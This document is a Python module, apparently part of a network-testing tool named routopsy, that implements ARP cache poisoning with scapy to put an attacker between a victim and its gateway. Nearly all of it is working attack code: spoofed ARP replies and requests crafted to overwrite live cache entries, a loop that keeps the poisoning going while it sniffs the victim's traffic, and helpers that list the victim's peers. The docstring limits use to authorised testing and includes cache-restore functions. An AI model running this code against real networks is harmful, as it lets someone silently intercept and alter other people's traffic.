"""ARP cache poisoning for on-path (MITM) interception.

ARP (RFC 826) has no authentication: a host caches whatever ``is-at`` reply it
hears for an IP. By unsolicited-ARP-replying to two endpoints -- telling a victim
that the gateway's IP is at *our* MAC, and the gateway that the victim's IP is at
*our* MAC -- the attacker inserts itself on the path between them. With host IP
forwarding enabled the traffic is relayed transparently, so the victim notices
nothing while the attacker sees (and could alter) every packet.

Commodity tools already do ARP MITM; routopsy's angle is *integration* -- the
intercepted conversation is fed into the same network-visibility report the L3
attacks produce, so an L2 foothold answers the same "what can I now see?"
question. This module keeps the wire primitives (resolve / poison / restore) and
the traffic-analysis helper (which peers the victim talks to) as small,
unit-testable pieces; orchestration lives in main.py.

WARNING: ARP MITM silently intercepts another host's traffic. Only run it on
networks you are authorised to test; always restore the caches afterwards.
"""

from scapy.all import Ether, ARP, IP, srp, sendp, AsyncSniffer


def resolve_mac(ip_addr, iface, timeout=2.0, retries=2):
    """ARP-resolve ``ip_addr`` on ``iface``; return its MAC or None."""
    request = Ether(dst='ff:ff:ff:ff:ff:ff') / ARP(op=1, pdst=ip_addr)
    for _ in range(retries):
        ans, _unans = srp(request, iface=iface, timeout=timeout, verbose=0)
        for _sent, received in ans:
            return received[ARP].hwsrc
    return None


def build_poison(target_ip, target_mac, spoof_ip, attacker_mac):
    """Craft one poisoning ARP reply.

    Tells ``target_ip`` (at ``target_mac``) that ``spoof_ip`` is now at
    ``attacker_mac`` -- an unsolicited ``is-at`` (op=2). Sent to both halves of a
    conversation, this lands the attacker on the path between them.
    """
    return (Ether(src=attacker_mac, dst=target_mac) /
            ARP(op=2, psrc=spoof_ip, hwsrc=attacker_mac,
                pdst=target_ip, hwdst=target_mac))


def build_poison_request(target_ip, target_mac, spoof_ip, attacker_mac):
    """Craft a poisoning ARP *request* (op=1) with a spoofed sender.

    A reply (``is-at``) alone will not overwrite a cache entry the target
    already holds as REACHABLE (Linux ignores unsolicited replies unless
    ``arp_accept`` is set). An ARP packet whose sender IP the target already has
    an entry for triggers the RFC-826 "merge" update regardless of op, so a
    request spoofing ``spoof_ip`` -> ``attacker_mac`` refreshes a live entry.
    """
    return (Ether(src=attacker_mac, dst=target_mac) /
            ARP(op=1, psrc=spoof_ip, hwsrc=attacker_mac,
                pdst=target_ip, hwdst=target_mac))


def poison_pair(victim_ip, victim_mac, gateway_ip, gateway_mac, attacker_mac, iface):
    """Send one round of bidirectional poisoning for a victim<->gateway path.

    Each direction is poisoned with both a reply (creates the entry if absent)
    and a request (merge-updates a pre-existing REACHABLE entry), so the attack
    lands whether or not the target already had the mapping cached.
    """
    for target_ip, target_mac, spoof_ip in (
            (victim_ip, victim_mac, gateway_ip),
            (gateway_ip, gateway_mac, victim_ip)):
        sendp(build_poison(target_ip, target_mac, spoof_ip, attacker_mac),
              iface=iface, verbose=0)
        sendp(build_poison_request(target_ip, target_mac, spoof_ip, attacker_mac),
              iface=iface, verbose=0)


def build_restore(target_ip, target_mac, real_ip, real_mac):
    """Craft a healing ARP reply that re-announces the *true* IP->MAC mapping."""
    return (Ether(src=real_mac, dst=target_mac) /
            ARP(op=2, psrc=real_ip, hwsrc=real_mac,
                pdst=target_ip, hwdst=target_mac))


def restore(victim_ip, victim_mac, gateway_ip, gateway_mac, iface, count=4):
    """Heal both caches by re-announcing the real mappings a few times."""
    for _ in range(count):
        sendp(build_restore(victim_ip, victim_mac, gateway_ip, gateway_mac),
              iface=iface, verbose=0)
        sendp(build_restore(gateway_ip, gateway_mac, victim_ip, victim_mac),
              iface=iface, verbose=0)


def mitm_and_capture(victim_ip, victim_mac, gateway_ip, gateway_mac,
                     attacker_mac, iface, duration, interval=2.0):
    """Hold the victim<->gateway MITM for ``duration``s, capturing the victim's
    IP traffic that now flows through us. Returns the captured packets.

    Caller is responsible for enabling host IP forwarding before and restoring
    the caches / forwarding after.
    """
    import time as _time
    sniffer = AsyncSniffer(iface=iface, filter='ip host {}'.format(victim_ip),
                           store=True)
    sniffer.start()
    try:
        deadline = _time.time() + duration
        while _time.time() < deadline:
            poison_pair(victim_ip, victim_mac, gateway_ip, gateway_mac,
                        attacker_mac, iface)
            _time.sleep(interval)
    finally:
        captured = sniffer.stop() or []
    return captured


def peer_ips_from_pairs(pairs, victim_ip):
    """Given (src_ip, dst_ip) pairs seen on the wire, return the victim's peers.

    A "peer" is the other endpoint of any IP conversation the victim is in --
    i.e. for a packet where the victim is src, the dst; where it is dst, the
    src. Excludes the victim itself. Returned sorted and de-duplicated. This is
    what the attacker "can now see" once on-path.
    """
    peers = set()
    for src, dst in pairs:
        if src == victim_ip and dst and dst != victim_ip:
            peers.add(dst)
        elif dst == victim_ip and src and src != victim_ip:
            peers.add(src)
    return sorted(peers)


def _ip_pairs_from_packets(packets):
    """Extract (src_ip, dst_ip) from the IP packets in a capture."""
    pairs = []
    for pkt in packets:
        if pkt.haslayer(IP):
            pairs.append((pkt[IP].src, pkt[IP].dst))
    return pairs


def observe_peers(packets, victim_ip):
    """Convenience: peers of ``victim_ip`` across a list of sniffed packets."""
    return peer_ips_from_pairs(_ip_pairs_from_packets(packets), victim_ip)
